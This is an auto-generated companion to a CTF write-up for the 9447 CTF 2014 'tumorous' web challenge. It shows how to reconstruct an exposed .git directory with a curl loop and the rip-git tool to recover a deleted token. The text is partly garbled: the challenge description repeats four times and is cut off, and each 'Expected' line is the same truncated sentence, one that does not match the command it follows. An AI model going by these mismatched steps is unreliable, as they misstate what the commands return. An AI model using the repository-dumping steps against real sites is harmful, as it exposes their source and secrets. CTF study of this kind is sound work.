# 9447 CTF 2014: tumorous

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A97592A558C7E5C6`
> Repository: ctfs/write-ups-2014
> Original path: 9447-ctf-2014/tumorous/README.md
> Source: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/9447-ctf-2014/tumorous/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 9447 CTF 2014
**Difficulty:** 

## Description

Note: This challenge is a harder version of the _bashful_ challenge. The page at contains: 13/2/2004: I learned how to html, yay! 12/4/2004: I learned how to use git, yay! 13/4/2004: Hidden my 'repository' so people can't access it. I have a feeling I will need to protect something soon. 08/9/2004: Forged a token from the whispering iron. It is very dear to me, I should protect it. 10/9/2004: I put my token in a text file to protect it from alien mind readers from planet Zblaargh. 10/9/2004: I can't forget my token. What do I do? 11/9/2004: I panicked and deleted the token. It is the work of evil doers. 12/9/2004: My token is lost. My life has no meaning now. I'm going to watch Louie season

## Concept

Note: This challenge is a harder version of the _bashful_ challenge. The page at contains: 13/2/2004: I learned how to html, yay! 12/4/2004: I learned how to use git, yay! 13/4/2004: Hidden my 'repository' so people can't access it. I have a feeling I will need to protect something soon. 08/9/2004: Forged a token from the whispering iron. It is very dear to me, I should protect it. 10/9/2004: I put my token in a text file to protect it from alien mind readers from planet Zblaargh. 10/9/2004: I can't forget my token. What do I do? 11/9/2004: I panicked and deleted the token. It is the work of evil doers. 12/9/2004: My token is lost. My life has no meaning now. I'm going to watch Louie season

## Objective

Reproduce the documented solution for 9447 CTF 2014: tumorous and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)
- Write-up (command 3)
- Alternate solution

## Tools

curl, file, john, git

## Phases

### analysis: Write-up

Note: This challenge is a harder version of the _bashful_ challenge. The page at contains: 13/2/2004: I learned how to html, yay! 12/4/2004: I learned how to use git, yay! 13/4/2004: Hidden my 'repository' so people can't access it. I have a feeling I will need to protect something soon. 08/9/2004: Forged a token from the whispering iron. It is very dear to me, I should protect it. 10/9/2004: I put my token in a text file to protect it from alien mind readers from planet Zblaargh. 10/9/2004: I c

```bash
cd $(mktemp -d /tmp/tumorous-XXXX)

git init

cd .git

ls -Rls
total 24
8 -rw-r--r--   1 mathias  wheel   23 Nov 30 15:24 HEAD
8 -rwxr--r--   1 mathias  wheel  137 Nov 30 15:24 config
8 -rw-r--r--   1 mathias  wheel   73 Nov 30 15:24 description
0 drwxr-xr-x  11 mathias  wheel  374 Nov 30 15:24 hooks
0 drwxr-xr-x   3 mathias  wheel  102 Nov 30 15:24 info
0 drwxr-xr-x   4 mathias  wheel  136 Nov 30 15:24 objects
0 drwxr-xr-x   4 mathias  wheel  136 Nov 30 15:24 refs

./hooks:
total 80
 8 -rwxr-xr-x  1 mathias  wheel   452 Nov 30 15:24 applypatch-msg.sample
 8 -rwxr-xr-x  1 mathias  wheel   896 Nov 30 15:24 commit-msg.sample
 8 -rwxr-xr-x  1 mathias  wheel   189 Nov 30 15:24 post-update.sample
 8 -rwxr-xr-x  1 mathias  wheel   398 Nov 30 15:24 pre-applypatch.sample
 8 -rwxr-xr-x  1 mathias  wheel  1642 Nov 30 15:24 pre-commit.sample
 8 -rwxr-xr-x  1 mathias  wheel  1352 Nov 30 15:24 pre-push.sample
16 -rwxr-xr-x  1 mathias  wheel  4951 Nov 30 15:24 pre-rebase.sample
 8 -rwxr-xr-x  1 mathias  wheel  1239 Nov 30 15:24 prepare-commit-msg.sample
 8 -rwxr-xr-x  1 mathias  wheel  3611 Nov 30 15:24 update.sample

./info:
total 8
8 -rw-r--r--  1 mathias  wheel  240 Nov 30 15:24 exclude

./objects:
total 0
0 drwxr-xr-x  2 mathias  wheel  68 Nov 30 15:24 info
0 drwxr-xr-x  2 mathias  wheel  68 Nov 30 15:24 pack

./objects/info:

./objects/pack:

./refs:
total 0
0 drwxr-xr-x  2 mathias  wheel  68 Nov 30 15:24 heads
0 drwxr-xr-x  2 mathias  wheel  68 Nov 30 15:24 tags

./refs/heads:

./refs/tags:
```

**Expected:** returns a 403 Forbidden status code, indicating that the .

### analysis: Write-up (command 2)

Note: This challenge is a harder version of the _bashful_ challenge. The page at contains: 13/2/2004: I learned how to html, yay! 12/4/2004: I learned how to use git, yay! 13/4/2004: Hidden my 'repository' so people can't access it. I have a feeling I will need to protect something soon. 08/9/2004: Forged a token from the whispering iron. It is very dear to me, I should protect it. 10/9/2004: I put my token in a text file to protect it from alien mind readers from planet Zblaargh. 10/9/2004: I c

```bash
mkdir -p /tmp/restored-git-repo/.git;
cd /tmp/restored-git-repo/.git;
mkdir -p {hooks,info,objects/{info,pack},refs/{heads,tags}};
for file in HEAD config description info/exclude refs/heads/master; do
  curl "http://tumorous.9447.plumbing/.git/${file}" > "${file}";
done;
cd ..;
```

**Expected:** returns a 403 Forbidden status code, indicating that the .

### analysis: Write-up (command 3)

Note: This challenge is a harder version of the _bashful_ challenge. The page at contains: 13/2/2004: I learned how to html, yay! 12/4/2004: I learned how to use git, yay! 13/4/2004: Hidden my 'repository' so people can't access it. I have a feeling I will need to protect something soon. 08/9/2004: Forged a token from the whispering iron. It is very dear to me, I should protect it. 10/9/2004: I put my token in a text file to protect it from alien mind readers from planet Zblaargh. 10/9/2004: I c

```bash
git log
fatal: bad object HEAD
```

**Expected:** returns a 403 Forbidden status code, indicating that the .

### exploitation: Alternate solution

This challenge is trivial to solve using rip-git:

```bash
perl ./rip-git.pl -v -u http://tumorous.9447.plumbing/.git/

cat token
<REDACTED_FLAG>
```

## Source

- Repository: `ctfs/write-ups-2014`
- Path: `9447-ctf-2014/tumorous/README.md`
- Commit: `b02bcbb2737907dd0aa39c5d4df1d1e270958f54`
- URL: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/9447-ctf-2014/tumorous/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
